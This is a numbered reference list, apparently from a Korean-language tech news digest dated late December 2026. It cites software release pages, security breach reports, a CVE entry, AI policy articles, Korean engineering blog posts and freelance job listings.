60. <a id="ref-60"></a>AI Intel Report, Marcus Vance, "Alibaba Qwen-Audio-4 Family Tops TTS Elo Leaderboard After Zhenwu 810 Post-Training" (2026-12-30 12:33 UTC) — https://aiintelreport.com/frontier-models/alibaba-qwen-audio-4-zhenwu-810-release
61. <a id="ref-61"></a>GitHub, XiaomiRobotics/Xiaomi-Robotics-2 (2026-12-30 technical blog 공개, 오픈소스·API 예정) — https://github.com/XiaomiRobotics/Xiaomi-Robotics-2
62. <a id="ref-62"></a>Hugging Face, "Models — Trending" (확인 2026-12-31 08:4x KST) — https://huggingface.co/models?sort=trending
63. <a id="ref-63"></a>GitHub, "anthropics/claude-code Releases" (최신 v2.1.358, 12-24 03:55 UTC, 확인 2026-12-31) — https://github.com/anthropics/claude-code/releases
64. <a id="ref-64"></a>GitHub, "openai/codex Releases" (최신 0.181.0-alpha.34, 12-28 18:03 UTC, 확인 2026-12-31) — https://github.com/openai/codex/releases
65. <a id="ref-65"></a>GitHub, "fastapi/fastapi Releases" (0.170.5 12-30 10:16 UTC ~ 0.170.8 12-30 18:53 UTC) — https://github.com/fastapi/fastapi/releases
66. <a id="ref-66"></a>GitHub, "pydantic/pydantic-ai Releases" (CLAI2 bleeding 태그 12-30 17:31 UTC, 릴리스 아님; 최신 v2.85.0 12-28) — https://github.com/pydantic/pydantic-ai/releases
67. <a id="ref-67"></a>GitHub, "langchain-ai/langgraph Releases" (최신 langgraph-checkpoint-postgres==3.3.1, 12-29 05:17 UTC) — https://github.com/langchain-ai/langgraph/releases
68. <a id="ref-68"></a>GitHub, "crewAIInc/crewAI 1.15.56" (12-27 21:56 UTC) — https://github.com/crewAIInc/crewAI/releases/tag/1.15.56
69. <a id="ref-69"></a>GitHub, "agno-agi/agno Releases" (최신 v3.3.6, 12-23) — https://github.com/agno-agi/agno/releases
70. <a id="ref-70"></a>GitHub, "google/adk-python Releases" (최신 v1.40.0·v2.17.1, 12-17~18) — https://github.com/google/adk-python/releases
71. <a id="ref-71"></a>GitHub, "openai/openai-agents-python Releases" (최신 v0.30.0, 12-24) — https://github.com/openai/openai-agents-python/releases
72. <a id="ref-72"></a>GitHub Changelog feed (최신 2026-12-26 20:43 UTC, 확인 2026-12-31) — https://github.blog/changelog/feed/
73. <a id="ref-73"></a>The GitHub Blog, Natalie Guevara, "Coding agents, automation, and Git under the hood: Top blog posts of 2026" (2026-12-30 16:00 UTC) — https://github.blog/ai-and-ml/generative-ai/coding-agents-automation-and-git-under-the-hood-top-blog-posts-of-2026/
74. <a id="ref-74"></a>The GitHub Blog, "Niels Provos on bcrypt, honeypots, AI agents, and imagining how things go wrong" (2026-12-29 16:00 UTC) — https://github.blog/security/niels-provos-on-bcrypt-honeypots-ai-agents-and-imagining-how-things-go-wrong/
75. <a id="ref-75"></a>Upstar, "Trending AI agents repos" (주간 12-24~30, 2026-12-30 22:56 UTC 갱신) — https://upstar.dev/t/ai-agents
76. <a id="ref-76"></a>CNCF Blog, Yiting Jiang (DaoCloud·MatrixHub maintainer), "Pull once, serve every replica: faster vLLM model loading with MatrixHub" (2026-12-30) — https://www.cncf.io/blog/2026/12/30/pull-once-serve-every-replica-faster-vllm-model-loading-with-matrixhub/
77. <a id="ref-77"></a>NSA, "Joint Statement from ONCD, NSA, and CISA on Recent Advances in Cryptographic and Cybersecurity Capabilities" (2026-12-02) — https://www.nsa.gov/Press-Room/Press-Releases-Statements/Press-Release-View/article/4662453/joint-statement-from-oncd-nsa-and-cisa-on-recent-advances-in-cryptographic-and/
78. <a id="ref-78"></a>White House, "Securing the Nation Against Advanced Cryptographic Attacks" (Executive Order 14412, 2026-06) — https://www.whitehouse.gov/presidential-actions/2026/06/securing-the-nation-against-advanced-cryptographic-attacks/
79. <a id="ref-79"></a>NSA, CSA "Immediate Actions to Push Toward Post-Quantum Cryptography" (2026-12-01 PDF) — https://media.defense.gov/2026/Dec/01/2004039413/-1/-1/0/CSA_Immediate_Actions_Push_Toward_PQC.PDF
80. <a id="ref-80"></a>BleepingComputer, "Coinbase says Christmas Day hack didn't affect customer funds" (2026-12-30 04:16 EST) — https://www.bleepingcomputer.com/news/security/coinbase-says-december-crypto-theft-didnt-affect-customers/
81. <a id="ref-81"></a>SecurityWeek, Ionut Arghire, "Oscar Health Data Breaches Impact 8.1 Million People" (2026-12-30 04:06 ET) — https://www.securityweek.com/oscar-health-data-breach-impacts-8-1-million-people/
82. <a id="ref-82"></a>SecurityWeek, Ionut Arghire, "ezTaxReturn Data Breach Impacts 2.6 Million People" (2026-12-30 02:23 ET) — https://www.securityweek.com/eztaxreturn-data-breach-impacts-2-6-million-people/
83. <a id="ref-83"></a>SecurityWeek, Ionut Arghire, "Wyoming Becomes Fourth State to Declare Cyber Emergency in December" (2026-12-30 04:03 ET) — https://www.securityweek.com/wyoming-becomes-fourth-state-to-declare-cyber-emergency-in-december/
84. <a id="ref-84"></a>BleepingComputer, "Princess Cruises phishing emails use real customer booking data" (2026-12-30 11:31 EST) — https://www.bleepingcomputer.com/news/security/princess-cruises-phishing-emails-use-real-customer-booking-data/
85. <a id="ref-85"></a>BleepingComputer, Bill Toulas, "Fake IT support hackers moved 44 GB of data to the cloud in 80 minutes" (2026-12-30 10:26 EST) — https://www.bleepingcomputer.com/news/security/fake-it-support-hackers-moved-44-gb-of-data-to-the-cloud-in-80-minutes/
86. <a id="ref-86"></a>AWS, "What's New — Recent Announcements" RSS (최신 2026-12-29 19:50 GMT, 확인 2026-12-31) — https://aws.amazon.com/about-aws/whats-new/recent/feed/
87. <a id="ref-87"></a>AWS What's New, "Amazon WorkSpaces now supports Identity and Access Management (IAM) roles for WorkSpaces Personal" (2026-12-29 17:10 GMT) — https://aws.amazon.com/about-aws/whats-new/2026/12/workspaces-iam-roles-personal/
88. <a id="ref-88"></a>Google Cloud, "Release notes" feed (최신 December 29, 2026, 확인 2026-12-31) — https://docs.cloud.google.com/feeds/gcp-release-notes.xml
89. <a id="ref-89"></a>Microsoft, "Azure service updates" RSS (최신 2026-12-28 16:59 UTC, 확인 2026-12-31) — https://www.microsoft.com/releasecommunications/api/v2/Azure/rss
90. <a id="ref-90"></a>Node.js, "dist index.json" (v27.0.0-alpha.0.6.0 12-29·LTS v26.15.1 12-17, 확인 2026-12-31) — https://nodejs.org/dist/index.json
91. <a id="ref-91"></a>GitHub, "JetBrains/kotlin Releases" (2.5.20-dev-9427~9434, 12-29 20:13 UTC~12-30 01:04 UTC) — https://github.com/JetBrains/kotlin/releases
92. <a id="ref-92"></a>Ladybird, Andreas Kling, "Ladybird is now available for Windows" (2026-12-30; alpha 2026.53.0) — https://ladybird.org/posts/windows-alpha/
93. <a id="ref-93"></a>Hacker News, "Ladybird is now available for Windows" (812점, 2026-12-30 16:50 UTC, item 51120999) — https://news.ycombinator.com/item?id=51120999
94. <a id="ref-94"></a>Go, "Downloads" (go1.28rc1 unstable·go1.27.5 stable, 확인 2026-12-31) — https://go.dev/dl/?mode=json&include=all
95. <a id="ref-95"></a>The Go Blog (최신 2026-12-17, 확인 2026-12-31) — https://go.dev/blog/
96. <a id="ref-96"></a>Rust, "channel-rust-stable.toml" (1.101.0, date 2026-12-24, 확인 2026-12-31) — https://static.rust-lang.org/dist/channel-rust-stable.toml
97. <a id="ref-97"></a>Rust, "channel-rust-beta.toml" (0.103.0-beta.3, date 2026-12-27, 확인 2026-12-31) — https://static.rust-lang.org/dist/channel-rust-beta.toml
98. <a id="ref-98"></a>Python, "Downloads release API" (3.16.0a3 12-15·3.15.3·3.14.11 12-08, 확인 2026-12-31) — https://www.python.org/api/v2/downloads/release/?is_published=true
99. <a id="ref-99"></a>GitHub, "spring-projects/spring-boot Releases" (최신 v4.2.1·v4.1.4·v4.0.11, 12-18) — https://github.com/spring-projects/spring-boot/releases
100. <a id="ref-100"></a>GitHub, "microsoft/TypeScript Releases" (최신 7.1.2, 12-17) — https://github.com/microsoft/TypeScript/releases
101. <a id="ref-101"></a>LWN.net, "[$] Paperless-ngx: a document-management system" (2026-12-30) — https://lwn.net/Articles/1107829/
102. <a id="ref-102"></a>LWN.net, "Security updates for Wednesday" (2026-12-30) — https://lwn.net/Articles/1117027/
103. <a id="ref-103"></a>GitHub, "containerd/containerd Releases" (최신 v2.4.4·v2.3.9, 12-22) — https://github.com/containerd/containerd/releases
104. <a id="ref-104"></a>GitHub, "moby/moby Releases" (최신 v29.10.2, 12-11) — https://github.com/moby/moby/releases
105. <a id="ref-105"></a>GitHub, "hashicorp/terraform Releases" (최신 v1.17.3, 12-07) — https://github.com/hashicorp/terraform/releases
106. <a id="ref-106"></a>GitHub, "opentofu/opentofu Releases" (v1.13.14·v1.12.16, 12-28) — https://github.com/opentofu/opentofu/releases
107. <a id="ref-107"></a>GitHub, "ollama/ollama Releases" (v0.41.0-rc0 12-29 23:45 UTC·rc1 12-30 01:05 UTC; 정식 최신 v0.40.26 12-25) — https://github.com/ollama/ollama/releases
108. <a id="ref-108"></a>StateScoop, Keely Quinlan, "'If Washington won't lead, states must': Five governors offer framework for regulating frontier AI development" (2026-12-30 18:56 UTC) — https://statescoop.com/if-washington-wont-lead-states-must-five-governors-offer-framework-for-regulating-frontier-ai-development/
109. <a id="ref-109"></a>Chip Dispatch, Sophie Lindqvist, "India's MeitY Consultation on AI Liability" (2026-12-30 16:05 UTC; MeitY 12-24 상담, 의견 마감 2027-01-31) — https://chipdispatch.com/articles/india-consults-on-ai-liability-across-models-apps-and-buyers
110. <a id="ref-110"></a>Hacker News, "SlopBench: Model judges prefer revised essays 69-100%, human raters only 8%" (21점, 2026-12-30 22:34 UTC, item 51125566) — https://news.ycombinator.com/item?id=51125566
111. <a id="ref-111"></a>GitHub, "modelcontextprotocol/registry Releases" (v1.8.54 12-29 17:41 UTC ~ v1.8.63 12-30 19:39 UTC) — https://github.com/modelcontextprotocol/registry/releases
112. <a id="ref-112"></a>GitHub, "modelcontextprotocol/servers Releases" (최신 v2.10.0, 12-25) — https://github.com/modelcontextprotocol/servers/releases
113. <a id="ref-113"></a>GitHub, "modelcontextprotocol/inspector Releases" (최신 2.21.0, 12-26) — https://github.com/modelcontextprotocol/inspector/releases
114. <a id="ref-114"></a>GitHub, "modelcontextprotocol/python-sdk Releases" (최신 v2.4.1, 12-21) — https://github.com/modelcontextprotocol/python-sdk/releases
115. <a id="ref-115"></a>GitHub, "modelcontextprotocol/typescript-sdk Releases" (최신 v2.6.0, 12-17) — https://github.com/modelcontextprotocol/typescript-sdk/releases
116. <a id="ref-116"></a>GitHub, xraymemory/shrooms.md ("LOG IN, TURN ON, FREAK OUT"; 확인 2026-12-31) — https://github.com/xraymemory/shrooms.md
117. <a id="ref-117"></a>Hacker News, "Shrooms.md – recreational drugs for your agent" (336점, 2026-12-30 16:34 UTC, item 51120843) — https://news.ycombinator.com/item?id=51120843
118. <a id="ref-118"></a>GitHub, "vllm-project/vllm Releases" (최신 v0.36.0, 12-25 10:21 UTC) — https://github.com/vllm-project/vllm/releases
119. <a id="ref-119"></a>GitHub, "sgl-project/sglang Releases" (최신 v1.0.1, 12-22) — https://github.com/sgl-project/sglang/releases
120. <a id="ref-120"></a>GitHub, "ggml-org/llama.cpp Releases" (야간 빌드 b13816~b13843, 2026-12-30) — https://github.com/ggml-org/llama.cpp/releases
121. <a id="ref-121"></a>GitHub, "mlflow/mlflow Releases" (최신 v3.19.0 12-21; model-catalog/latest 태그 12-30 23:21 UTC 갱신) — https://github.com/mlflow/mlflow/releases
122. <a id="ref-122"></a>Hugging Face, "Blog feed" (최신 2026-12-21, 확인 2026-12-31) — https://huggingface.co/blog/feed.xml
123. <a id="ref-123"></a>NVD, CVE-2026-160460 (Langfuse, published 2026-12-30 17:18 UTC, CVSS 4.0 9.4) — https://nvd.nist.gov/vuln/detail/CVE-2026-160460
124. <a id="ref-124"></a>GitHub, "langfuse/langfuse Releases" (CVE 참조 릴리스 v3.227.3·v4.106.0; 최신 v4.107.0 12-29 16:04 UTC) — https://github.com/langfuse/langfuse/releases/tag/v4.106.0
125. <a id="ref-125"></a>GitHub, "Arize-ai/phoenix Releases" (@arizeai/phoenix-otel 3.1.3·evals 2.10.0·client 8.3.0·cli 1.29.0, 12-30 23:22 UTC; arize-phoenix v23.5.0 12-29 18:44 UTC) — https://github.com/Arize-ai/phoenix/releases
126. <a id="ref-126"></a>GitHub, "open-telemetry/opentelemetry-collector-releases" (v0.168.0-nightly.202612300210, 12-30 02:10 UTC) — https://github.com/open-telemetry/opentelemetry-collector-releases/releases
127. <a id="ref-127"></a>GitHub, "prometheus/prometheus Releases" (최신 3.17.0, 12-11) — https://github.com/prometheus/prometheus/releases
128. <a id="ref-128"></a>Karrot (당근마켓), "'But the Job Is Running Fine': Rebuilding MySQL CDC at Karrot" (2026-12-30) — https://velopers.kr/post/11614
129. <a id="ref-129"></a>요기요, "AI 에이전트로 만든 인프라 요청 자동화" (2026-12-30) — https://velopers.kr/post/11606
130. <a id="ref-130"></a>AWS, "AWS 환경에서의 양자 내성 암호(PQC) 전환 가이드" (2026-12-30) — https://velopers.kr/post/11601
131. <a id="ref-131"></a>클라우드메이트, "개인정보위 AI 에이전트 안내서 핵심 요약: 법적 리스크 줄이는 실무 체크리스트" (2026-12-30) — https://velopers.kr/post/11602
132. <a id="ref-132"></a>메가존클라우드, "GitHub (microsoft/Agensh) — 중앙 오케스트레이터 없이 1,024 에이전트 확장, 분산 멀티에이전트 하네스 내부 설계 분석" (2026-12-30) — https://velopers.kr/post/11604
133. <a id="ref-133"></a>메가존클라우드, "Azure Functions Hosted Skills — 이벤트 기반 서버리스에 AI 추론을 결합하는 마크다운 우선 아키텍처" (2026-12-30) — https://velopers.kr/post/11605
134. <a id="ref-134"></a>미리디, "백엔드 개발자로 일하다가 AI 커넥터 팀까지 맡게 된 이야기" (2026-12-30) — https://velopers.kr/post/11600
135. <a id="ref-135"></a>라인, "Medallion 아키텍처로 QA 데이터 파이프라인 만들기: 알림과 대시보드로 살펴보는 데이터 재사용" (2026-12-30) — https://velopers.kr/post/11609
136. <a id="ref-136"></a>올리브영, "올리브영 미국 첫 매장의 정산 시스템을 6개월 동안 구축하며 내린 결정들" (2026-12-30) — https://velopers.kr/post/11608
137. <a id="ref-137"></a>올리브영, "증정 행사 검색을 percolate 쿼리에서 일반 문서 검색으로 바꾸기까지" (2026-12-30) — https://velopers.kr/post/11607
138. <a id="ref-138"></a>비브로스, "병원 EMR 연동은 왜 실시간 MQTT를 두고 폴링으로 돌아갔을까?" (2026-12-30) — https://velopers.kr/post/11612
139. <a id="ref-139"></a>네이버 클라우드 플랫폼, "[클로바 시선 #62] 목소리에 담긴 인지 건강의 단서: 치매 조기 신호를 찾는 두 가지 접근" (2026-12-30) — https://velopers.kr/post/11610
140. <a id="ref-140"></a>위시켓 프로젝트 목록 (확인 2026-12-31 08:4x KST) — https://project.wishket.com/project/
141. <a id="ref-141"></a>위시켓, "Tableau 기반 데이터 파이프라인·대시보드 구축 데이터 엔지니어" (160352, 12-30 등록) — https://project.wishket.com/project/160352/
142. <a id="ref-142"></a>위시켓, "MiPlatform 기반 보험사 계정계 시스템 풀스택 개발 및 운영" (160351, 12-30 등록) — https://project.wishket.com/project/160351/
143. <a id="ref-143"></a>위시켓, "Nutanix/VMware 기반 조선사 인프라 전환 및 스토리지 교체 엔지니어" (160358, 12-30 등록) — https://project.wishket.com/project/160358/
144. <a id="ref-144"></a>위시켓, "Java/Spring 기반 1금융권 간편결제 서비스 개발 및 운영" (160317, 12-28 등록) — https://project.wishket.com/project/160317/
145. <a id="ref-145"></a>위시켓, "Java/React/Next.js 기반 웹·앱 서비스 풀스택 운영 및 유지보수 (재택, 주 20시간)" (160323, 12-28 등록) — https://project.wishket.com/project/160323/
146. <a id="ref-146"></a>위시켓, "Java/Spring 기반 공공기관 웹 시스템 구축·고도화 백엔드 개발" (160299, 12-24 등록) — https://project.wishket.com/project/160299/
147. <a id="ref-147"></a>위시켓, "React Native/Next.js 기반 글로벌 부동산 공동중개 플랫폼 풀스택 개발 (재택)" (160347, 12-29 등록) — https://project.wishket.com/project/160347/
